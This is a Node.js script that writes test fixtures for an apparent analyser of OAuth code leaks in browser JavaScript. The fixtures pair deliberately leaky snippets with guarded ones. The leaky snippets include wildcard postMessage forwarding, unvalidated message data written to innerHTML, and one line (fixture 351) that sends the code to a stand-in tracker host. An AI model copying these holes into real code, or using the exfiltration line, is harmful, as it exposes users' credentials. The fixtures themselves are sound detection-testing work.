'use strict';
// Writes v10 fixtures 340-367 (single files + project dirs).
const fs = require('fs');
const path = require('path');
const FX = path.join(__dirname, '..', 'fixtures');
function single(name, code) {
  fs.writeFileSync(path.join(FX, name), code);
}
function project(dir, files) {
  const d = path.join(FX, dir);
  fs.mkdirSync(d, { recursive: true });
  for (const [name, code] of Object.entries(files)) fs.writeFileSync(path.join(d, name), code);
}

// ---- cross-window projects ----
project('340-crosswindow-storage-leak', {
  'writer.js': `// v10 fixture 340: storage round-trip LEAK.
// The callback page persists the code under one key; a second page
// reads the SAME key back and forwards it wildcard.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
localStorage.setItem('oauth-code', code);
`,
  'reader.js': `// v10 fixture 340: reader half — same key, wildcard forward.
const code = localStorage.getItem('oauth-code');
window.parent.postMessage({ code: code }, '*');
`,
});
project('341-crosswindow-storage-key-mismatch', {
  'writer.js': `// v10 fixture 341: storage round-trip TRAP (different keys).
// The code is stored under 'oauth-code'; the reader reads 'other-key'
// — a different key is NOT a taint path.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
localStorage.setItem('oauth-code', code);
`,
  'reader.js': `// v10 fixture 341: reader half — different key, wildcard forward.
const code = localStorage.getItem('other-key');
window.parent.postMessage({ code: code }, '*');
`,
});
project('342-crosswindow-storage-sanitised', {
  'writer.js': `// v10 fixture 342: storage round-trip TRAP (sanitised write).
// The code is redacted before storage, so no tainted write exists and
// no cross-file path starts here — even though the reader reads the
// same key back.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
function redact(value) { return '[redacted]'; }
localStorage.setItem('oauth-code', redact(code));
`,
  'reader.js': `// v10 fixture 342: reader half — same key, wildcard forward.
const code = localStorage.getItem('oauth-code');
window.parent.postMessage({ code: code }, '*');
`,
});
project('343-crosswindow-window-name', {
  'popup.js': `// v10 fixture 343: window.name LEAK.
// The popup writes the current URL (credential-bearing) into
// window.name; the name survives navigation, so a later page reads it.
const url = window.location.href;
window.name = url;
`,
  'reader.js': `// v10 fixture 343: reader half — reads window.name, forwards wildcard.
const carried = window.name;
window.parent.postMessage({ url: carried }, '*');
`,
});
project('344-crosswindow-window-name-no-sink', {
  'popup.js': `// v10 fixture 344: window.name, read but never sunk (no leak).
const url = window.location.href;
window.name = url;
`,
  'reader.js': `// v10 fixture 344: reader half — reads window.name, sinks nothing.
const carried = window.name;
void carried;
`,
});
project('345-crosswindow-broadcastchannel', {
  'sender.js': `// v10 fixture 345: BroadcastChannel LEAK.
// A guarded listener posts the code into channel 'auth'; any
// same-origin context on that channel can read it.
const bc = new BroadcastChannel('auth');
window.addEventListener('message', (event) => {
  if (event.origin !== window.location.origin) return;
  bc.postMessage({ code: event.data.code });
});
`,
  'receiver.js': `// v10 fixture 345: receiver half — same channel, wildcard forward.
const bc = new BroadcastChannel('auth');
bc.onmessage = (event) => {
  window.parent.postMessage({ code: event.data.code }, '*');
};
`,
});
project('346-crosswindow-broadcastchannel-mismatch', {
  'sender.js': `// v10 fixture 346: BroadcastChannel TRAP (different channels).
const bc = new BroadcastChannel('auth');
window.addEventListener('message', (event) => {
  if (event.origin !== window.location.origin) return;
  bc.postMessage({ code: event.data.code });
});
`,
  'receiver.js': `// v10 fixture 346: receiver half — a DIFFERENT channel, no path.
const bc = new BroadcastChannel('other');
bc.onmessage = (event) => {
  window.parent.postMessage({ code: event.data.code }, '*');
};
`,
});
project('347-crosswindow-broadcastchannel-guarded', {
  'sender.js': `// v10 fixture 347: BroadcastChannel TRAP (guarded receiver).
// The receiver validates origin exactly and forwards addressed — the
// chain is blocked, not a leak.
const bc = new BroadcastChannel('auth');
window.addEventListener('message', (event) => {
  if (event.origin !== window.location.origin) return;
  bc.postMessage({ code: event.data.code });
});
`,
  'receiver.js': `// v10 fixture 347: receiver half — exact origin check, addressed send.
const bc = new BroadcastChannel('auth');
bc.onmessage = (event) => {
  if (event.origin !== window.location.origin) return;
  window.parent.postMessage({ code: event.data.code }, window.location.origin);
};
`,
});
project('348-crosswindow-messagechannel', {
  'channel.js': `// v10 fixture 348: shared MessageChannel module — the two ports
// are exported so the sender and receiver import opposite ends.
const ch = new MessageChannel();
export const port1 = ch.port1;
export const port2 = ch.port2;
`,
  'sender.js': `// v10 fixture 348: sender half — posts the code on port1.
import { port1 } from './channel.js';
window.addEventListener('message', (event) => {
  if (event.origin !== window.location.origin) return;
  port1.postMessage({ code: event.data.code });
});
`,
  'receiver.js': `// v10 fixture 348: receiver half — listens on the paired port2,
// forwards the code wildcard.
import { port2 } from './channel.js';
port2.onmessage = (event) => {
  window.parent.postMessage({ code: event.data.code }, '*');
};
`,
});
project('349-crosswindow-postmessage-chain', {
  'opener.js': `// v10 fixture 349: cross-window postMessage chain LEAK.
// The opener posts the code to its popup with targetOrigin '*'; the
// popup receives it unguarded and forwards it wildcard.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
const popup = window.open('/popup.html', 'oauth');
popup.postMessage({ code: code }, '*');
`,
  'popup.js': `// v10 fixture 349: popup half — unguarded receipt, wildcard forward.
window.addEventListener('message', (event) => {
  const code = event.data.code;
  window.parent.postMessage({ code: code }, '*');
});
`,
});
project('350-crosswindow-postmessage-chain-blocked', {
  'opener.js': `// v10 fixture 350: cross-window chain TRAP (guarded receipt).
// Same opener as 349, but the popup validates origin exactly and
// forwards addressed — the chain stops at the receipt.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
const popup = window.open('/popup.html', 'oauth');
popup.postMessage({ code: code }, '*');
`,
  'popup.js': `// v10 fixture 350: popup half — exact origin check, addressed send.
window.addEventListener('message', (event) => {
  if (event.origin !== window.location.origin) return;
  const code = event.data.code;
  window.parent.postMessage({ code: code }, window.location.origin);
});
`,
});

// ---- Referer fixtures (single file) ----
single('351-referer-leak.js', `// v10 fixture 351: Referer leak — LEAK (network-exfiltration).
// The code rides in a third-party fetch URL; the analyst must confirm
// the host is untrusted.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
fetch('https://tracker.example/collect?code=' + code);
`);
single('352-referer-suppressed-no-referrer.js', `// v10 fixture 352: Referer leak SUPPRESSED (fetch-init policy).
// The page URL carries the code and the page fetches a third-party
// URL — but referrerPolicy 'no-referrer' means the Referer header
// carries nothing. Not a leak.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
fetch('https://tracker.example/ping', { referrerPolicy: 'no-referrer' });
void code;
`);
single('353-referer-suppressed-element-policy.js', `// v10 fixture 353: Referer leak SUPPRESSED (element policy).
// The image's referrerPolicy is set before its src, so the third-party
// pixel load sends no Referer. Not a leak.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
const img = new Image();
img.referrerPolicy = 'no-referrer';
img.src = 'https://tracker.example/pixel.png';
void code;
`);
single('354-referer-same-origin.js', `// v10 fixture 354: Referer, same-origin target (not a leak).
// The subresource URL is relative, so the Referer never leaves the
// origin.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
fetch('/ping');
void code;
`);
single('355-referer-suppressed-strict-origin.js', `// v10 fixture 355: Referer leak SUPPRESSED (strict-origin-when-
// cross-origin). Cross-site, only the origin is sent — the code in
// the path/query is not disclosed. Not a leak.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
fetch('https://tracker.example/ping', { referrerPolicy: 'strict-origin-when-cross-origin' });
void code;
`);

// ---- token-exchange fixtures (single file) ----
single('356-exchange-body.js', `// v10 fixture 356: token exchange — code in the POST body.
// Callback page exchanges the code exactly once at the token endpoint.
// (No session cookie in this file, so the correlation is unverified
// here; the defended case is project fixture 360.)
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
const state = params.get('state');
if (code && state === 'SYNTHETIC_STATE') {
  fetch('/token', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ code: code, grant_type: 'authorization_code' }) });
}
`);
single('357-exchange-compromised.js', `// v10 fixture 357: token exchange COMPROMISED.
// The code is posted wildcard to the opener BEFORE the exchange
// completes, so the exchange is compromised — one stitched finding
// with the ordering as evidence.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
window.opener.postMessage({ code: code }, '*');
fetch('/token', { method: 'POST', body: JSON.stringify({ code: code }) });
`);
single('358-exchange-query.js', `// v10 fixture 358: token exchange — code in the POST URL query.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
fetch('/token?code=' + code, { method: 'POST' });
`);
single('359-exchange-reused.js', `// v10 fixture 359: token exchange — code consumed TWICE.
// The code is exchanged twice, so it is not single-use and the
// correlation stays unverified.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
fetch('/token', { method: 'POST', body: JSON.stringify({ code: code }) });
fetch('/token', { method: 'POST', body: JSON.stringify({ code: code }) });
`);

// ---- exchange-defended project ----
project('360-exchange-defended', {
  'callback.js': `// v10 fixture 360: token exchange DEFENDED (project).
// The callback page exchanges the code exactly once, leaks nothing
// before the exchange, and the server sets the session cookie with
// HttpOnly + Secure + SameSite — positive defence evidence.
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
const state = params.get('state');
if (code && state === 'SYNTHETIC_STATE') {
  fetch('/token', { method: 'POST', body: JSON.stringify({ code: code, grant_type: 'authorization_code' }) });
}
`,
  'server.js': `// v10 fixture 360: server half — session cookie, all three flags.
function handleToken(req, res) {
  res.writeHead(200, { 'Set-Cookie': 'session=SYNTHETIC_SESSION; HttpOnly; Secure; SameSite=Lax; Path=/' });
  res.end('{}');
}
module.exports = { handleToken };
`,
});

// ---- structural framework roles (single file) ----
single('361-minified-loader-structural.js', `// v10 fixture 361: minified loader — role found structurally.
// The name is stripped (a, e), but the shape survives: a function
// reading a request.url searchParams for code/state IS a loader.
export async function a({ request: e }) {
  const t = new URL(e.url).searchParams;
  return { code: t.get('code'), state: t.get('state') };
}
`);
single('362-minified-server-action-structural.js', `// v10 fixture 362: minified server action — role found by directive.
// Anonymous, but the function-level 'use server' directive plus a
// formData.get('code') is a server action whatever it is called.
export default async function (formData) {
  'use server';
  const code = formData.get('code');
  return { code };
}
`);
single('363-minified-route-handler-structural.js', `// v10 fixture 363: minified route handler — role found structurally.
// The method name is stripped (a), but the function redirects with the
// code in the target URL — a callback route handler.
export async function a(request) {
  const url = new URL(request.url);
  const code = url.searchParams.get('code');
  return Response.redirect('/done?code=' + code);
}
`);

// ---- bus-module collision project ----
project('364-bus-module-collision', {
  'busA.js': `// v10 fixture 364: bus module A (one of two buses sharing the
// identifier 'bus' and the channel 'auth').
export const bus = {
  emit(channel, data) { void channel; void data; },
  on(channel, handler) { void channel; void handler; },
};
`,
  'busB.js': `// v10 fixture 364: bus module B — same identifier, same channel,
// a DIFFERENT bus. Attribution must follow the module, not the name.
export const bus = {
  emit(channel, data) { void channel; void data; },
  on(channel, handler) { void channel; void handler; },
};
`,
  'emitterA.js': `// v10 fixture 364: guarded emitter on busA.
import { bus } from './busA.js';
window.addEventListener('message', (event) => {
  if (event.origin !== 'https://app.example.com') return;
  bus.emit('auth', event);
});
`,
  'emitterB.js': `// v10 fixture 364: unguarded emitter on busB.
import { bus } from './busB.js';
window.addEventListener('message', (event) => {
  bus.emit('auth', event);
});
`,
  'subA.js': `// v10 fixture 364: subscriber on busA — inherits emitterA's EXACT.
import { bus } from './busA.js';
bus.on('auth', (event) => {
  document.body.innerHTML = event.data.html;
});
`,
  'subB.js': `// v10 fixture 364: subscriber on busB — emitterB never validates.
import { bus } from './busB.js';
bus.on('auth', (event) => {
  document.body.innerHTML = event.data.html;
});
`,
});

// ---- sourcemap chain-end projects ----
project('365-sourcemap-chain-absent-with-map', {
  'bundle.js': `window.addEventListener('message',function(e){if(e.origin!=='https://app.example.com')return;window.parent.postMessage(e.data,'https://app.example.com')});\n//# sourceMappingURL=bundle.js.map\n`,
  'bundle.js.map': JSON.stringify({ version: 3, file: 'bundle.js', sources: ['intermediate.js'], sourcesContent: ['// placeholder\n'], names: [], mappings: 'AAAA' }),
  // intermediate.js itself is ABSENT, but its map is on disk: the chain
  // ends 'source-absent-with-sibling-map' (link unconfirmed).
  'intermediate.js.map': JSON.stringify({ version: 3, file: 'intermediate.js', sources: ['original.js'], sourcesContent: ['// original\n'], names: [], mappings: 'AAAA' }),
  'original.js': '// original\n',
});
project('366-sourcemap-chain-absent-no-map', {
  'bundle.js': `window.addEventListener('message',function(e){if(e.origin!=='https://app.example.com')return;window.parent.postMessage(e.data,'https://app.example.com')});\n//# sourceMappingURL=bundle.js.map\n`,
  'bundle.js.map': JSON.stringify({ version: 3, file: 'bundle.js', sources: ['intermediate.js'], sourcesContent: ['// placeholder\n'], names: [], mappings: 'AAAA' }),
  // intermediate.js AND intermediate.js.map are both absent: the chain
  // ends 'source-absent'.
  'original.js': '// original\n',
});

// ---- Referer meta-policy page (scan fixture, not a benchmark fixture) ----
project('367-referer-meta-policy', {
  'index.html': `<!doctype html><html><head><meta name="referrer" content="no-referrer"></head><body><script>
const params = new URLSearchParams(window.location.search);
const code = params.get('code');
fetch('https://tracker.example/ping');
void code;
</script></body></html>
`,
});
console.log('fixtures written');
